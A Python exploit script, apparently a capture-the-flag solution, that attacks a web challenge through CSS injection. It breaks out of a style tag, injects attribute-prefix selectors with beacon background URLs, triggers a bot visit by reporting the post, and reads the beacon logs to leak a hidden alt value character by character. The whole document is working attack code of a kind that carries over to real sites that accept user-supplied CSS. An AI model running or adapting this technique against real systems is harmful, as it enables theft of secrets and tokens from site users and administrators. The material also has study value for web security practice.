import requests, time, sys, string

BASE = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"
s = requests.Session()
s.get(BASE + "/")  # get cookie

CHARSET = string.ascii_letters + string.digits + "{}_-!@#$%^&*()+=:;,.<>?/|~`'\" \\[]"

def css_escape(c):
    # escape for CSS string literal
    if c == '\\':
        return '\\\\'
    if c == '"':
        return '\\"'
    return c

def next_id():
    r = s.post(BASE + "/post", data={"title": "p", "body": "p"}, allow_redirects=False)
    loc = r.headers["Location"]
    return int(loc.rsplit("/", 1)[-1])

def try_prefix(prefix):
    nid = next_id() + 1
    rules = []
    for i, c in enumerate(CHARSET):
        val = prefix + c
        esc = css_escape(c)
        sel_val = css_escape(prefix) + esc
        rules.append(f'*[alt^="{sel_val}"]{{background:url(/px/{nid}?c={i})}}')
    css_payload = "".join(rules)
    payload = f'/* </style><style>{css_payload}</style><style> */ x{{color:red}}'
    r = s.post(BASE + "/post", data={"title": "p", "body": "p", "css": payload}, allow_redirects=False)
    loc = r.headers["Location"]
    got_id = int(loc.rsplit("/", 1)[-1])
    assert got_id == nid, f"id mismatch expected {nid} got {got_id}"
    r2 = s.post(BASE + "/report", data={"id": got_id})
    time.sleep(2.5)
    r3 = s.get(f"{BASE}/post/{got_id}/views")
    data = r3.json()
    for entry in data:
        b = entry["beacon"]
        if "?c=" in b:
            idx = int(b.split("?c=")[1])
            return CHARSET[idx]
    return None

def main():
    prefix = sys.argv[1] if len(sys.argv) > 1 else ""
    max_len = 80
    for _ in range(max_len):
        c = try_prefix(prefix)
        if c is None:
            print(f"NO MATCH at prefix={prefix!r}, stopping")
            break
        prefix += c
        print(f"progress: {prefix!r}")
        if prefix.endswith("}"):
            print("Looks complete:", prefix)
            break
    print("FINAL:", prefix)

if __name__ == "__main__":
    main()
